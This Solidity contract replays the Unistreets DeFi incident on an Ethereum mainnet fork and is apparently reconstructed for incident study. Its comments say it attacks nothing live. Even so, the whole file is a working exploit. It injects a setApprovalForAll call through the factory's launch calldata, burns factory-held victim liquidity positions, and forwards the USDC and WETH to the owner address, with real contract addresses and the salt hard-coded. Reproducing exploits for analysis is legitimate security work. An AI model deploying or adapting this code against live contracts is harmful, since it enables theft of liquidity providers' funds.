// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { IERC20 } from "./interfaces/IERC20.sol";
import { IPositionManager, PoolKey } from "./interfaces/IPositionManager.sol";
import { IUnistreetsFactory } from "./interfaces/IUnistreetsFactory.sol";

/// @notice Exact Ethereum-mainnet replay helper for the Unistreets incident.
/// @dev Reconstructed from the on-chain trace and the DeFiHackLabs reproduction.
///      It uses the real factory, the real V4 PositionManager, the same CPOC
///      salt, and the seven victim positions burned in the incident. It does not
///      deploy or attack anything on a live network; the fork test only executes
///      it against historical state supplied by the caller's archive RPC.
contract UnistreetsForkAttack {
    IUnistreetsFactory private constant FACTORY = IUnistreetsFactory(0xFB60CD0B36aD4bD839b91767a6Ad9055AB6aD825);
    IPositionManager private constant POSM = IPositionManager(0xbD216513d74C8cf14cf4747E6AaA6420FF64ee9e);
    address private constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address private constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

    bytes4 private constant INITIALIZE_POOL = IPositionManager.initializePool.selector;
    uint160 private constant SQRT_PRICE_1_1 = 79_228_162_514_264_337_593_543_950_336;
    uint8 private constant BURN_POSITION = 0x03;
    uint8 private constant TAKE_PAIR = 0x11;
    bytes32 private constant SALT = 0xbd28cbac70a00af863747d3d417bf978587d808789d912874b92f6f45c473354;

    address public immutable owner;

    constructor() {
        owner = msg.sender;
    }

    function attack(uint256[] calldata tokenIds, address[] calldata cur0, address[] calldata cur1) external {
        require(tokenIds.length == cur0.length && tokenIds.length == cur1.length, "length mismatch");

        // 1. Throwaway launch with setApprovalForAll(this, true) injected as
        //    modifyCalldata. posm.multicall runs it as the factory.
        address cpoc = FACTORY.predict(SALT);
        (address currency0, address currency1) = cpoc < WETH ? (cpoc, WETH) : (WETH, cpoc);
        PoolKey memory key =
            PoolKey({ currency0: currency0, currency1: currency1, fee: 10_000, tickSpacing: 200, hooks: address(0) });

        bytes memory initCalldata = abi.encodeWithSelector(INITIALIZE_POOL, key, SQRT_PRICE_1_1);
        bytes memory modifyCalldata =
            abi.encodeWithSelector(IPositionManager.setApprovalForAll.selector, address(this), true);

        IUnistreetsFactory.Params memory p = IUnistreetsFactory.Params({
            name: "constructor-poc",
            symbol: "CPOC",
            supply: 1_000_000e18,
            pairedStock: WETH,
            seedAmount: 1_000_000e18,
            salt: SALT,
            description: "",
            image: "",
            website: "",
            twitter: "",
            holdersShare: false
        });
        IUnistreetsFactory.SeedBuys memory sb;

        // forge-lint: disable-next-line(unused-return)
        FACTORY.launch(p, initCalldata, modifyCalldata, sb);

        // 2. Burn each factory-custodied victim position and take both
        //    currencies to this contract.
        for (uint256 i; i < tokenIds.length; i++) {
            _burnAndTake(tokenIds[i], cur0[i], cur1[i]);
        }

        // 3. Forward the liquid proceeds to the attacker EOA.
        require(IERC20(USDC).transfer(owner, IERC20(USDC).balanceOf(address(this))), "usdc transfer failed");
        require(IERC20(WETH).transfer(owner, IERC20(WETH).balanceOf(address(this))), "weth transfer failed");
    }

    function _burnAndTake(uint256 tokenId, address currency0, address currency1) internal {
        bytes memory actions = abi.encodePacked(BURN_POSITION, TAKE_PAIR);
        bytes[] memory params = new bytes[](2);
        params[0] = abi.encode(tokenId, uint128(0), uint128(0), bytes(""));
        params[1] = abi.encode(currency0, currency1, address(this));

        POSM.modifyLiquidities(abi.encode(actions, params), block.timestamp + 300);
    }
}
